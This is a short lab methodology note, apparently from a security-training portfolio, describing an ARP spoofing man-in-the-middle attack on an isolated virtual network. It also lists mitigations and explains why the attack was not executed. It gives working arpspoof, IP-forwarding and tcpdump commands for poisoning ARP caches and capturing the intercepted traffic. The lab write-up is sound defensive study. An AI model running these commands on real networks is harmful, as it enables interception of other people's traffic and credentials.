# ARP spoofing simulation — methodology

Full execution requires the attacker-01 VM on intnet (10.10.10.0/24).

## Setup inside attacker-01

sudo apt install -y dsniff ettercap-text-only
sudo sysctl -w net.ipv4.ip_forward=1

## Poison ops-01 and gateway ARP caches (both directions)

sudo arpspoof -i enp0s8 -t 10.10.10.10 10.10.10.1 &
sudo arpspoof -i enp0s8 -t 10.10.10.1 10.10.10.10 &

## Capture the intercepted stream

sudo tcpdump -i enp0s8 -w arp-spoofed.pcap

## Evidence on ops-01 side

Running ip neigh on ops-01 after the spoof would show the attacker's MAC
listed against the gateway IP — the signature of a successful MITM.

## Defensive controls that mitigate this

- Static ARP entries for critical hosts (/etc/ethers)
- Dynamic ARP Inspection on managed switches (not applicable to intnet)
- 802.1X / MACsec authentication at layer 2
- Mandatory TLS for all internal services (prevents credential theft on MITM)
- Host-level ARP watchers (arpwatch, suricata)

For this portfolio, the attack is documented methodologically rather than
executed, because the SSH hardening (Week 3, PasswordAuthentication no)
and TLS layer (Week 5) already neutralise the credential-theft objective
of an ARP spoof against this host.
